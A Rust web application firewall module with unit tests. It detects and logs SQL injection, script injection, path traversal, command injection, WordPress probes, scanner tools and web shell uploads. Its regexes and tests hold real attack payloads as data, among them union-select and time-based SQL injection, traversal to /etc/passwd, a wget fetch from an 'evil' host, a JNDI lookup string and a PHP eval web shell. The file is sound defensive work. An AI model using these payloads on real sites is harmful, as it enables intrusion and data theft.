//! Looks at requests before they reach a website and turns away what is clearly an attack: SQL injection,
//! scripts in addresses, files outside of the website, known tricks against WordPress and PHP, programs
//! uploaded through forms. The rules are strict about shape, so words like "select" or "union" alone never count.
//! What is stopped or found is written down for the owner, the reseller and the administrator.
use super::{guard, scan};
use crate::{db::J, state::S};
use hyper::{HeaderMap, header};
use regex::bytes::{RegexSet, RegexSetBuilder};
use rusqlite::params;
use serde_json::{json, Value};
use std::{collections::HashMap, net::IpAddr, sync::{Mutex, OnceLock, atomic::{AtomicU8, Ordering}}};

/// What each kind of attack is called. The pages translate these.
const SQL: &str = "SQL injection";
const XSS: &str = "Script in the address";
const PATH: &str = "Access to files outside of the website";
const CODE: &str = "Running commands";
const WP: &str = "Known WordPress attack";
const PROBE: &str = "Search for secret files";
const TOOL: &str = "Attack tool";
pub const UPLOAD: &str = "Upload of a dangerous program";

/// Asked of every value of an address, a form or JSON. Everything is decoded, in lower case, with single spaces.
const VALUES: &[(&str, &str)] = &[
    (SQL, r"\bunion (all |distinct )?\(?select (null|[0-9@*'\x22]|0x|[a-z_]+\(|[a-z0-9_.`]+ ?,)"),
    (SQL, r"['\x22)] ?(or|and|\|\||&&) \(?['\x22(]?([a-z0-9]+)['\x22)]? ?(=|like|<|>) ?['\x22(]?[a-z0-9]+['\x22)]?( ?(--|#|;|/\*|$)| (or|and) )"),
    (SQL, r"['\x22)] ?(or|and) (['\x22][^'\x22]{0,20}['\x22] ?= ?['\x22]|1 ?= ?1\b)"),
    (SQL, r"^-?[0-9]+ (or|and) \(?([0-9]+ ?[=<>] ?[0-9]+|select |sleep\()"),
    (SQL, r"\b(sleep|pg_sleep) ?\( ?[0-9.]+ ?\)|\bbenchmark ?\( ?[0-9]{4,}|\bwaitfor delay ['\x22]"),
    (SQL, r"\b(extractvalue|updatexml) ?\(.{0,40}(concat|0x|select)|\binto (outfile|dumpfile) ['\x22]|\bload_file ?\(|\bxp_cmdshell\b"),
    (SQL, r"\bselect .{1,200}\bfrom (information_schema|mysql|pg_catalog|sqlite_master|wp_users)\b"),
    (SQL, r"['\x22)] ?; ?(drop|delete|insert|update|alter|truncate) (table|from|into|[a-z0-9_`]+ set) "),
    (CODE, r"\$\{ ?(jndi|\$\{)[^}]{0,80}(:|\})|^\(\) ?\{ ?:;"),
    (CODE, r"(^|[;|&`\n]|\$\() ?(wget|curl|fetch) [^ ]{0,20} ?-?[^ ]* ?https?://|[;|&`] ?(/bin/|/usr/bin/)?(ba|da|z)?sh( -[ci]|$| ?<)|[;|&`] ?(cat|head|tail|less) /(etc|proc|home)/"),
    (CODE, r"^(php|phar|expect|zip|compress\.zlib|glob)://|\bphp://(filter|input)|^data:(text/plain|application/x-httpd-php)[;,]"),
    (PATH, r"(\.\.[/\\]){2,}[^ ]*(etc|proc|windows|boot\.ini|wp-config|\.env|\.htpasswd|passwd|id_rsa|access\.log|configuration\.php)|(\.\.[/\\]){5,}"),
    (PATH, r"^(file://)?/(etc/(passwd|shadow|hosts|group)|proc/(self|version|[0-9]+)|root/\.ssh)"),
];
/// Asked of values in the address only. People do write such things into forms, for example when they edit a page.
const ADDRESS: &[(&str, &str)] = &[
    (XSS, r"< ?/?script\b|<(svg|img|iframe|body|video|audio|details|object|embed|input|a|marquee|math|style|div)\b[^>]{0,300}[ /'\x22]on[a-z]{3,25} ?=|<iframe\b[^>]{0,200}src|^ ?javascript ?:[^ ]|['\x22] ?on(error|load|mouseover|focus|click|toggle) ?= ?['\x22]?[a-z]+ ?\("),
    (CODE, r"<\?(php|=)|\b(allow_url_include|auto_prepend_file|disable_functions) ?=|\b(eval|assert|system|passthru|shell_exec) ?\( ?(\$_|['\x22]|base64_decode)"),
    (WP, r"(^|[/\\.])wp-config\.php|revslider_(show_image|ajax_action).{0,40}\.\."),
];
/// Asked of the path itself.
const PATHS: &[(&str, &str)] = &[
    (PROBE, r"/(\.env(\.[a-z]+)?|\.git/(config|head|index|objects)|\.svn/entries|\.aws/credentials|\.ssh/|\.htpasswd|id_rsa)\b"),
    (PROBE, r"/wp-config\.php[.~_]|/wp-config\.(bak|old|txt|save|zip)|/(backup|dump|database|db|site|www)\.(sql|sql\.gz)$"),
    (CODE, r"/eval-stdin\.php|/(php-?cgi|php-cgi\.exe|php)\.exe|/cgi-bin/.*(/bin/|\.\.)|/boaform/|/hnap1|/_ignition/execute-solution"),
    (WP, r"/wp-content/(uploads|upgrade|languages)/.*\.(php[0-9]?|phtml|phar)$"),
    (WP, r"/(wso|c99|r57|b374k|alfa|alfanew|alfacgiapi|wp-conflg|wp-confiq|shell|marijuana|filemanager-shell)\.php$"),
    (PATH, r"\.\.[/\\]"),
];
const TOOLS: &str = r"(?i)\b(sqlmap|nikto|acunetix|nessus|openvas|wpscan|dirbuster|gobuster|feroxbuster|havij|w3af|zmeu|jorgee|commix|masscan|nuclei|fimap|whatweb|joomscan)\b|^ffuf|fuzz faster u fool|^\(\) ?\{";

struct Rules { values: RegexSet, address: RegexSet, paths: RegexSet, tools: RegexSet }
fn rules() -> &'static Rules {
    static R: OnceLock<Rules> = OnceLock::new();
    let set = |v: &[(&str, &str)]| RegexSetBuilder::new(v.iter().map(|r| r.1)).unicode(false).build().expect("rules");
    R.get_or_init(|| Rules { values: set(VALUES), address: set(ADDRESS), paths: set(PATHS), tools: RegexSetBuilder::new([TOOLS]).unicode(false).build().expect("rules") })
}
fn first(s: &RegexSet, names: &[(&'static str, &str)], v: &[u8]) -> Option<&'static str> { s.matches(v).iter().next().map(|i| names[i].0) }

/// Decoded until nothing changes, at most three times, because attacks are often wrapped twice.
fn plain(v: &str, form: bool) -> Vec<u8> {
    let mut b = if form { v.replace('+', " ").into_bytes() } else { v.as_bytes().to_vec() };
    for _ in 0..3 {
        let n: Vec<u8> = percent_encoding::percent_decode(&b).collect();
        if n == b { break }
        b = n;
    }
    // Comments stand between words to hide them: union/**/select, un/**/ion.
    let (mut out, mut i) = (Vec::with_capacity(b.len()), 0);
    while i < b.len() {
        if b[i..].starts_with(b"/*") { if let Some(n) = b[i + 2..].windows(2).position(|w| w == b"*/") {
            // MySQL runs what stands in /*!50000 ... */
            if b.get(i + 2) == Some(&b'!') { let inner: Vec<u8> = b[i + 3..i + 2 + n].iter().skip_while(|c| c.is_ascii_digit()).copied().collect(); if out.last() != Some(&b' ') { out.push(b' ') } out.extend(inner.to_ascii_lowercase()); }
            if out.last() != Some(&b' ') { out.push(b' ') }
            i += n + 4;
            continue;
        } }
        match b[i] {
            0 => {}
            c if c.is_ascii_whitespace() => if out.last() != Some(&b' ') { out.push(b' ') },
            c => out.push(c.to_ascii_lowercase()),
        }
        i += 1;
    }
    out
}
/// Longer texts are articles and the like.
const LONG: usize = 4000;
fn value(v: &str, form: bool) -> Option<&'static str> { let v = &v.as_bytes()[..v.len().min(LONG)]; let p = plain(&String::from_utf8_lossy(v), form); first(&rules().values, VALUES, &p) }

/// What is wrong with an address, if anything.
pub fn address(path: &str, query: &str, headers: &HeaderMap) -> Option<&'static str> {
    let r = rules();
    let p = plain(path, false);
    if let Some(x) = first(&r.paths, PATHS, &p).or_else(|| first(&r.address, ADDRESS, &p).filter(|x| *x != WP)).or_else(|| first(&r.values, VALUES, &p)) { return Some(x) }
    for q in query.split('&').take(500).filter(|q| !q.is_empty()) {
        let (k, v) = q.split_once('=').unwrap_or(("", q));
        for part in [k, v] {
            if part.len() < 4 { continue }
            let t = plain(part, true);
            if let Some(x) = first(&r.values, VALUES, &t).or_else(|| first(&r.address, ADDRESS, &t)) { return Some(x) }
        }
        // "-d allow_url_include=1" hides in the name and the value together.
        if k.starts_with('-') || k.starts_with("%AD") || k.starts_with("%ad") { if let Some(x) = first(&r.address, ADDRESS, &plain(q, true)) { return Some(x) } }
    }
    let agent = headers.get(header::USER_AGENT).map(|v| v.as_bytes()).unwrap_or_default();
    if r.tools.is_match(agent) { return Some(TOOL) }
    for h in [header::USER_AGENT, header::REFERER, header::HeaderName::from_static("x-forwarded-for"), header::HeaderName::from_static("x-api-version")] {
        if let Some(v) = headers.get(h) { let v = plain(&String::from_utf8_lossy(v.as_bytes()), false); if first(&r.values, VALUES, &v) == Some(CODE) { return Some(CODE) } }
    }
    None
}
/// What is wrong with the content that came along, if anything.
pub fn body(path: &str, kind: &str, data: &[u8]) -> Option<&'static str> {
    let k = kind.to_ascii_lowercase();
    if k.starts_with("application/x-www-form-urlencoded") || k.is_empty() {
        let text = String::from_utf8_lossy(data);
        return text.split('&').take(2000).filter_map(|q| q.split_once('=').map(|x| x.1)).filter(|v| v.len() >= 4 && v.len() <= LONG).find_map(|v| value(v, true));
    }
    if k.starts_with("application/json") {
        fn walk(v: &Value, n: &mut u32) -> Option<&'static str> {
            *n += 1;
            if *n > 5000 { return None }
            match v { Value::String(s) if s.len() >= 4 && s.len() <= LONG => value(s, false), Value::Array(a) => a.iter().find_map(|x| walk(x, n)), Value::Object(o) => o.values().find_map(|x| walk(x, n)), _ => None }
        }
        return serde_json::from_slice(data).ok().and_then(|v| walk(&v, &mut 0));
    }
    if path.to_lowercase().ends_with("/xmlrpc.php") {
        // Hundreds of password guesses in one request.
        let t = data.to_ascii_lowercase();
        let has = |n: &[u8]| t.windows(n.len()).filter(|w| *w == n).count();
        if has(b"system.multicall") > 0 && has(b"wp.getusersblogs") + has(b"wp.getcategories") > 3 { return Some(WP) }
        return None;
    }
    if k.starts_with("multipart/form-data") { return multipart(kind, data) }
    None
}
fn multipart(kind: &str, data: &[u8]) -> Option<&'static str> {
    let b = kind.split(';').find_map(|p| { let (k, v) = p.trim().split_once('=')?; k.trim().eq_ignore_ascii_case("boundary").then(|| v.trim().trim_matches('"').to_string()) }).filter(|b| !b.is_empty() && b.len() <= 100)?;
    let mark = format!("--{b}").into_bytes();
    let mut cuts = vec![];
    let mut i = 0;
    while i + mark.len() <= data.len() && cuts.len() < 2000 { if data[i..].starts_with(&mark) { cuts.push(i); i += mark.len() } else { i += 1 } }
    cuts.push(data.len());
    for w in cuts.windows(2) {
        let part = &data[w[0] + mark.len().min(w[1] - w[0])..w[1]];
        let Some(e) = part.windows(4).position(|x| x == b"\r\n\r\n") else { continue };
        let (head, text) = (String::from_utf8_lossy(&part[..e]), &part[e + 4..]);
        let low = head.to_lowercase();
        match low.find("filename") {
            Some(f) => {
                let name = head.get(f..).and_then(|h| h.split_once('=')).map(|x| x.1.trim_start_matches(['"', '\'']).split(['"', '\r', '\n', ';']).next().unwrap_or("").to_string()).unwrap_or_default();
                if scan::judge(&format!("x/{name}"), text).is_some_and(|j| j.0 == "bad") { return Some(UPLOAD) }
            }
            None => if text.len() <= LONG { if let Some(x) = value(&String::from_utf8_lossy(text), false) { return Some(x) } },
        }
    }
    None
}

// ---- Settings ----
static MODE: AtomicU8 = AtomicU8::new(0);
/// 0 stops attacks, 1 only writes them down, 2 does nothing.
pub fn mode() -> u8 { MODE.load(Ordering::Relaxed) }
pub fn reload(app: &S) { MODE.store(match app.db.setting("shield").as_str() { "watch" => 1, "off" => 2, _ => 0 }, Ordering::Relaxed) }
/// The choice of one website: off, and paths that are left alone.
#[derive(Default)]
pub struct Choice { pub off: bool, pub skip: Vec<String> }
impl Choice {
    pub fn read(v: &Value) -> Self { Choice { off: v.b("off"), skip: v["skip"].as_array().into_iter().flatten().filter_map(|s| s.as_str()).map(|s| s.to_lowercase()).collect() } }
    pub fn covers(&self, path: &str) -> bool { let p = path.to_lowercase(); !self.off && !self.skip.iter().any(|s| p == *s || s.ends_with('/') && p.starts_with(s.as_str())) }
}

// ---- What happened ----
struct Seen { n: i64, path: String, at: i64 }
/// Account, website, address, what it was and whether it was stopped.
type Key = (i64, i64, IpAddr, &'static str, bool);
fn book() -> &'static Mutex<HashMap<Key, Seen>> { static B: OnceLock<Mutex<HashMap<Key, Seen>>> = OnceLock::new(); B.get_or_init(Default::default) }
/// An attack on a website. True when the request must not go on.
pub fn caught(app: &S, owner: i64, domain: i64, ip: IpAddr, what: &'static str, path: &str) -> bool {
    let stop = mode() == 0;
    {
        let mut b = book().lock().unwrap();
        let key = (owner, domain, guard::net(ip), what, stop);
        // A flood from everywhere must not fill the memory.
        if b.len() < 5000 || b.contains_key(&key) {
            let s = b.entry(key).or_insert(Seen { n: 0, path: String::new(), at: 0 });
            s.n += 1;
            s.at = chrono::Utc::now().timestamp();
            s.path = path.chars().filter(|c| !c.is_control()).take(300).collect();
        }
    }
    if stop { guard::attack(app, ip) }
    stop
}
/// Write down what was collected. The same attack of the same address within an hour is one line.
pub fn flush(app: &S) {
    let all: Vec<_> = std::mem::take(&mut *book().lock().unwrap()).into_iter().collect();
    for ((owner, domain, ip, what, stopped), s) in all { note(app, owner, domain, &ip.to_string(), "request", what, &s.path, if stopped { "stopped" } else { "seen" }, s.n, s.at) }
}
#[allow(clippy::too_many_arguments)]
pub fn note(app: &S, owner: i64, domain: i64, ip: &str, kind: &str, what: &str, path: &str, done: &str, n: i64, at: i64) {
    let r = app.db.exec("UPDATE incidents SET n=n+?1,at=?2,path=?3 WHERE id=(SELECT id FROM incidents WHERE user_id=?4 AND domain_id=?5 AND ip=?6 AND what=?7 AND done=?8 AND kind='request' AND ?9='request' AND first>?2-3600 ORDER BY id DESC LIMIT 1)",
        params![n, at, path, owner, domain, ip, what, done, kind]);
    if r.unwrap_or(0) == 0 {
        if let Err(e) = app.db.exec("INSERT INTO incidents(user_id,domain_id,ip,kind,what,path,done,n,first,at) VALUES(?1,?2,?3,?4,?5,?6,?7,?8,?9,?9)", params![owner, domain, ip, kind, what, path, done, n, at]) { tracing::warn!("incident: {e}") }
    }
}
pub fn tidy(app: &S) {
    let _ = app.db.exec("DELETE FROM incidents WHERE at<? OR id<(SELECT MAX(id) FROM incidents)-50000", [chrono::Utc::now().timestamp() - super::options::INCIDENT_DAYS.days()]);
}
pub fn look(app: &S) -> Value {
    json!({"mode": match mode() { 1 => "watch", 2 => "off", _ => "on" }, "upload": app.db.setting("scan_upload") != "0", "auto": app.db.setting("scan_auto") == "1"})
}

#[cfg(test)]
mod tests {
    use super::*;
    fn q(query: &str) -> Option<&'static str> { address("/index.php", query, &HeaderMap::new()) }
    #[test]
    fn stops_attacks() {
        for (x, w) in [
            ("id=1%20UNION%20SELECT%201,2,3", SQL), ("id=-1'+union+all+select+null,null--+-", SQL), ("id=1/**/UNION/**/SELECT/**/user,pass/**/from/**/x", SQL), ("id=1+/*!50000union*/+/*!50000select*/+1,2", SQL),
            ("u=admin'+or+'1'='1", SQL), ("u=x'+OR+1=1--", SQL), ("id=1+and+1=1", SQL), ("id=1%27%20AND%20SLEEP(5)--", SQL), ("id=1+AND+(SELECT+1+FROM+(SELECT(SLEEP(5)))a)", SQL), ("id=extractvalue(1,concat(0x7e,version()))", SQL), ("q=1';drop+table+users;", SQL), ("id=1%2527%2520union%2520select%25201", SQL),
            ("id=1+union+select+table_name+from+information_schema.tables", SQL),
            ("s=%3Cscript%3Ealert(1)%3C/script%3E", XSS), ("s=%22%3E%3Cimg+src=x+onerror=alert(1)%3E", XSS), ("u=javascript:alert(1)", XSS), ("s=%22+onmouseover=%22alert(1)", XSS),
            ("page=../../../../etc/passwd", PATH), ("f=/etc/passwd", PATH), ("f=..%252f..%252f..%252fetc%252fpasswd", PATH), ("f=/proc/self/environ", PATH),
            ("page=php://filter/convert.base64-encode/resource=index", CODE), ("page=data:text/plain;base64,PD9w", CODE), ("x=;wget+http://evil/x.sh", CODE), ("x=$%7Bjndi:ldap://evil/a%7D", CODE), ("%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input", CODE), ("x=|cat+/etc/passwd", CODE),
            ("action=revslider_show_image&img=../wp-config.php", WP),
        ] { assert_eq!(q(x), Some(w), "{x}") }
        for (p, w) in [("/.env", PROBE), ("/.git/config", PROBE), ("/wp-config.php.bak", PROBE), ("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", CODE), ("/wp-content/uploads/2026/12/a.php", WP), ("/wso.php", WP), ("/a/%2e%2e/%2e%2e/etc/passwd", PATH), ("/static/..%2f..%2fx", PATH)] { assert_eq!(address(p, "", &HeaderMap::new()), Some(w), "{p}") }
        let mut h = HeaderMap::new();
        h.insert(header::USER_AGENT, "sqlmap/1.7".parse().unwrap());
        assert_eq!(address("/", "", &h), Some(TOOL));
    }
    #[test]
    fn leaves_visitors_alone() {
        for x in [
            "s=student+union+select+committee", "s=union+and+select", "s=select+a+plan+from+the+list", "q=rock+'n'+roll+or+jazz", "q=tom's+and+jerry's", "q=O'Brien+and+Sons", "q=1+and+2", "q=it's+5+or+6", "q=a+%3D+b", "q=%E0%B8%AA%E0%B8%A7%E0%B8%B1%E0%B8%AA%E0%B8%94%E0%B8%B5",
            "url=https%3A%2F%2Fexample.com%2Fa%3Fb%3Dc", "redirect_to=https%3A%2F%2Fx.com%2Fwp-admin%2F&reauth=1", "q=javascript+tutorial", "q=javascript%3A+the+good+parts", "q=how+to+sleep+better", "path=../images/a.png", "q=%3C3+you", "q=script+writing", "q=x+%3C+5", "q=sh+tv", "q=a%26b;c", "q=curl+hair;wavy", "q=drop+table+tennis",
            "filter[price]=10-20&filter[color]=red&sort=-date", "_wpnonce=abc123&action=edit&post=12", "callback=jQuery1234_5678&_=1700000000", "utm_source=a&fbclid=IwAR0-x_Y", "q=select+*+from", "doc=/etc/about", "code=4/0AX4XfWh-abc&scope=email%20profile", "state=eyJhIjoiYiJ9&x=100%25", "data=SGVsbG8gd29ybGQ=", "q=onclick+handler", "q=sleep(deep)", "img=photo.php.jpg",
            "q=%22blue%22+or+%22red%22", "q=(blue)+and+(red)", "load%5B%5D=jquery-core,jquery-migrate&ver=6.5",
        ] { assert_eq!(q(x), None, "{x}") }
        for p in ["/", "/wp-admin/post.php", "/blog/how-to-select-a-union", "/wp-content/uploads/2026/12/a.jpg", "/.well-known/security.txt", "/assets/app.env.js", "/shop/shell-necklace.php", "/a..b/c", "/environment", "/wp-login.php", "/สวัสดี"] { assert_eq!(address(p, "", &HeaderMap::new()), None, "{p}") }
        for a in ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36", "Googlebot/2.1 (+http://www.google.com/bot.html)", "curl/8.0", "WordPress/6.5; https://x.com"] { let mut h = HeaderMap::new(); h.insert(header::USER_AGENT, a.parse().unwrap()); assert_eq!(address("/", "", &h), None, "{a}") }
    }
    #[test]
    fn bodies() {
        let form = "application/x-www-form-urlencoded";
        assert_eq!(body("/login", form, b"user=admin'+or+'1'%3D'1&pass=x"), Some(SQL));
        assert_eq!(body("/login", form, b"user=admin&pass=it's+me+or+you"), None);
        assert_eq!(body("/wp-admin/post.php", form, b"content=%3Cscript%3Ealert(1)%3C%2Fscript%3E+%3C%3Fphp+echo+1"), None, "editing a page");
        assert_eq!(body("/api", "application/json", br#"{"a":[{"q":"1' UNION SELECT 1,2"}]}"#), Some(SQL));
        assert_eq!(body("/api", "application/json; charset=utf-8", br#"{"text":"the union will select him, or her"}"#), None);
        let mp = |name: &str, t: &str| format!("--AB\r\nContent-Disposition: form-data; name=\"t\"\r\n\r\nhello\r\n--AB\r\nContent-Disposition: form-data; name=\"f\"; filename=\"{name}\"\r\nContent-Type: image/png\r\n\r\n{t}\r\n--AB--\r\n").into_bytes();
        assert_eq!(body("/up", "multipart/form-data; boundary=AB", &mp("a.php", "<?php @eval($_POST['x']);")), Some(UPLOAD));
        assert_eq!(body("/up", "multipart/form-data; boundary=\"AB\"", &mp("a.jpg", "GIF89a<?php eval($_POST[1]); ?>")), Some(UPLOAD));
        assert_eq!(body("/up", "multipart/form-data; boundary=AB", &mp("plugin.php", "<?php function a() { return 1; }")), None);
        assert_eq!(body("/xmlrpc.php", "text/xml", "<methodName>system.multicall</methodName>".to_string().repeat(1).as_bytes()), None);
        assert_eq!(body("/xmlrpc.php", "text/xml", format!("<methodName>system.multicall</methodName>{}", "<string>wp.getUsersBlogs</string>".repeat(50)).as_bytes()), Some(WP));
    }
    #[test]
    fn choices() {
        let c = Choice::read(&json!({"skip": ["/api/run", "/tools/"]}));
        assert!(c.covers("/") && c.covers("/api/runner") && !c.covers("/API/run") && !c.covers("/tools/x"));
        assert!(!Choice::read(&json!({"off": true})).covers("/"));
    }
}
